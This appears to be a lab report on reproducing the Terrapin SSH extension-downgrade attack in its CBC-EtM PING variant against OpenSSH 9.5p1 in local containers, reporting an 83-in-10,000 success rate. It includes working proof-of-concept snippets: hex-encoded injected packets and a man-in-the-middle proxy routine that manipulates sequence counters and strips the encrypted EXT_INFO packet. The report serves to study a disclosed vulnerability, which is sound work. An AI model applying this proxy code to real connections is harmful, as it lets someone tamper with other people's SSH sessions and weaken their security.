# Experiment 4 — CBC-EtM Extension Downgrade Using PING

## 1. Objective

This experiment evaluates the probabilistic CBC-EtM extension-downgrade attack using the OpenSSH PING/PONG mechanism. The attack combines handshake sequence-counter manipulation with removal of the server's encrypted EXT_INFO packet. A PING injected toward the server elicits a larger encrypted response than the UNKNOWN variant used in Experiment 3.

The completed benchmark reported **83 successful attempts out of 10,000**, yielding an observed success rate of **0.83%** against an OpenSSH 9.5p1 client. Success follows the benchmark's authentication-stage classifier rather than successful account login.

## 2. Experimental configuration

| Parameter | Configuration |
|---|---|
| Client | OpenSSH 9.5p1 |
| Server | OpenSSH 9.5p1 |
| Cipher configured by benchmark | aes128-cbc |
| MAC configured by benchmark | hmac-sha2-256-etm@openssh.com |
| Server endpoint | 127.0.0.1:2200 |
| Client's proxy endpoint | 127.0.0.1:2201 |
| Attack variant | CBC-EtM (Ping) |
| Trials | 10,000 |
| Networking | Docker host networking |
| Username | victim |

The client connects to the proxy on port 2201. The proxy establishes a connection to the server on port 2200 and modifies handshake traffic before relaying subsequent communication.

### Recorded execution

The benchmark was launched from the original artifact project with:

```bash
bash scripts/bench-ext-downgrade.sh
```

The recorded selections were attack option **2 — CBC-EtM (Ping)** and client option **1 — OpenSSH 9.5p1**.

### Preserved artifacts

| File | Purpose |
|---|---|
| [Benchmark launcher](scripts/bench-ext-downgrade.sh) | Trial configuration, connection loop, and success classifier |
| [PING attack implementation](scripts/ext_downgrade_cbc_ping.py) | Handshake manipulation and packet removal |
| [Benchmark screenshot](evidence/benchmark_result.png) | Terminal evidence of configuration and aggregate result |
| [Benchmark summary](logs/benchmark_summary.txt) | Labelled transcription of the recorded result |

## 3. Benchmark method

The launcher initializes the trial count and success counter:

```bash
TRIALS=10000
SUCCESS=0
```

The PING selection chooses:

```bash
POC_VARIANT_NAME="CBC-EtM (Ping)"
POC_IMAGE="terrapin-artifacts/ext-downgrade-cbc-ping"
```

Both OpenSSH endpoints are configured with:

```bash
-o Ciphers=aes128-cbc -o MACs=hmac-sha2-256-etm@openssh.com
```

For each attempt, the launcher starts a client container, waits for the connection attempt to finish, checks its final log line, and removes the container. The OpenSSH classifier is:

```bash
docker logs -n 1 "$CLIENT_CONTAINER_NAME" 2>&1 | grep "Permission denied" > /dev/null 2>&1
if [[ $? -eq 0 ]]; then
  SUCCESS=$((SUCCESS + 1))
fi
```

A final line containing `Permission denied` is counted as successful because it indicates progression to authentication rather than immediate transport failure. The classifier does not require acceptance of credentials or establishment of a logged-in session.

## 4. Attack implementation

### Packet construction

The implementation defines both an unrecognized message and a PING packet:

```python
rogue_unknown_msg = unhexlify('0000000C060900000000000000000000')
rogue_ping_msg = unhexlify('0000010C07C0000000FF' + 255 * '00' + '00000000000000')
```

| PING field | Value | Meaning |
|---|---|---|
| Packet length | 0000010C | 268 bytes following the four-byte length field |
| Padding length | 07 | Seven padding bytes |
| Message number | C0 | 192, SSH_MSG_PING |
| Data-string length | 000000FF | 255 bytes |
| Data | 255 zero bytes | Payload to be reflected in the PONG response |
| Padding | Seven zero bytes | Packet padding |

The complete injected PING is 272 bytes. The UNKNOWN packet is 16 bytes and uses message number 9, unrecognized in the tested context. UNKNOWN describes this crafted packet; it is not a standard SSH message name.

### Client-side counter manipulation

The proxy exchanges version strings and forwards KEXINIT messages. It then receives the client's key-exchange initiation and performs:

```python
client_kex_init = client_socket.recv(35000)
client_socket.send(rogue_unknown_msg)
_ = client_socket.recv(35000)
server_socket.send(client_kex_init)
```

The client receives an extra unrecognized packet and produces an SSH_MSG_UNIMPLEMENTED reply. The proxy reads and suppresses that reply, then forwards the previously received key-exchange initiation to the server.

This affects both client-side packet counters: processing the injected packet advances the receive counter, and generating the suppressed response advances the send counter. The corresponding extra packets have not yet been processed by the server.

### Server-side PING injection

The proxy waits briefly and reads the server response:

```python
sleep(0.5)
server_response = server_socket.recv(35000)
server_socket.send(rogue_ping_msg)
```

The injected PING provides the extra incoming packet at the server corresponding to the client's suppressed response. It also elicits a PONG response carrying the reflected data. This substitutes a larger server response for the short UNIMPLEMENTED response generated by the UNKNOWN variant.

The PING is sent before the proxy forwards the server's NEWKEYS to the client. At this point, the client's outgoing key transition is still pending in the intended handshake sequence; the injected packet is sent in the pre-transition client-to-server direction. The server can already have activated encryption for its outgoing direction, allowing the generated PONG to be encrypted.

### EXT_INFO removal

The implementation locates the boundary after the unencrypted key-exchange reply and NEWKEYS:

```python
server_kex_reply_length = LENGTH_FIELD_LENGTH + int.from_bytes(
    server_response[0:4], byteorder='big')
server_newkeys_start = server_kex_reply_length
server_newkeys_length = LENGTH_FIELD_LENGTH + int.from_bytes(
    server_response[server_newkeys_start:server_newkeys_start + 4],
    byteorder='big')
server_extinfo_start = server_newkeys_start + server_newkeys_length
client_socket.send(server_response[:server_extinfo_start])
```

With `LENGTH_FIELD_LENGTH = 4`, the code uses the visible packet lengths to forward only the prefix ending after NEWKEYS. The remaining suffix, intended to contain encrypted EXT_INFO, is omitted. The proxy does not decrypt EXT_INFO or forge its authentication tag.

After the attack routine returns, two threads forward later traffic between the client and server.

The implementation assumes the relevant server messages arrive in the same read buffer. Its half-second delay supports that laboratory assumption but does not implement complete SSH framing over arbitrarily segmented TCP traffic. Diffie–Hellman group exchange is explicitly unsupported by this PoC.

## 5. Why PING changes the probabilistic outcome

Removing EXT_INFO compensates for the extra packet counted by the client, allowing later SSH sequence numbers to align. With CBC encryption, however, the retained packet also depends on the final ciphertext block of the removed packet as its chaining value.

Because the client lacks that block, the first plaintext block of the next retained packet is corrupted during decryption. Later blocks can decrypt correctly because their preceding ciphertext blocks remain available. The corruption is therefore concentrated in the first block rather than randomizing the entire response.

Under Encrypt-then-MAC, the retained ciphertext can pass integrity verification once sequence numbers align, while the incorrect chaining value still corrupts the initial decrypted plaintext. Continued communication depends on the resulting fields satisfying the client's packet-parsing and message-handling requirements.

The PING variant supplies a larger encrypted response through PONG. Packet length and implementation-specific handling affect the probability that the corrupted plaintext is accepted. This mechanism motivates the comparison with UNKNOWN; it does not imply the same probability for all SSH clients.

## 6. Recorded result

The screenshot records:

```text
[+] Selected PoC variant: 'CBC-EtM (Ping)'
[+] Benchmarking PoC success rate against OpenSSH 9.5p1 client using PoC proxy at 127.0.0.1:2201
[+] Progress: 10000 / 10000 connection attempts done
[+] Benchmarking done: 83 out of 10000 connection attempts successful
```

The launcher then reports stopping and removing the remaining artifact containers.

![Completed CBC-EtM PING benchmark](evidence/benchmark_result.png)

The observed success rate is:

```text
83 / 10000 = 0.0083 = 0.83%
```

| Measure | Observed result |
|---|---:|
| Completed attempts | 10,000 |
| Benchmark-classified successes | 83 |
| Attempts not classified as successful | 9,917 |
| Observed success rate | 0.83% |

The unsuccessful category includes all attempts that did not meet the final-line classifier. Without individual trial transcripts, these attempts cannot be separated into parsing, transport, or other execution failure categories.

## 7. Comparison with Experiment 3

The recorded UNKNOWN and PING batches both used an OpenSSH 9.5p1 client and server with the same configured CBC-EtM algorithms and trial count.

| Measure | UNKNOWN, Experiment 3 | PING, Experiment 4 |
|---|---:|---:|
| Attempts | 10,000 | 10,000 |
| Classified successes | 7 | 83 |
| Observed success rate | 0.07% | 0.83% |

The PING batch produced 76 more classified successes. Its observed rate was approximately **11.86 times** the UNKNOWN rate, an absolute increase of **0.76 percentage points**.

These results show a higher continuation rate for PING in the recorded OpenSSH batches, while continuation remained uncommon. The comparison is between two empirical batches; it is not a universal probability or a claim about PuTTY behavior. In particular, percentages obtained against PuTTY should not be used as the expected numerical target for this OpenSSH recording.

## 8. Evidence scope and conclusion

The screenshot preserves the benchmark's completed aggregate result, and the summary file explicitly identifies its contents as a transcription. The launcher removes each client container after evaluating its final log line and removes the server and proxy containers during final cleanup. Individual trial logs were not retained by this procedure.

Accordingly, the observed result establishes 83 benchmark-classified continuations in 10,000 attempts. It does not provide a per-success transcript of EXT_INFO removal, direct counter measurements, or evidence of successful account login.

The experiment demonstrates the intended probabilistic continuation behavior of the CBC-EtM PING benchmark under its authentication-stage classifier. The implementation combines client-side UNKNOWN injection and response suppression, server-side PING injection, and removal of the encrypted EXT_INFO suffix. Relative to the UNKNOWN batch, the recorded PING batch increased the empirical success rate from 0.07% to 0.83% while retaining the implementation-dependent probability of surviving CBC plaintext corruption.
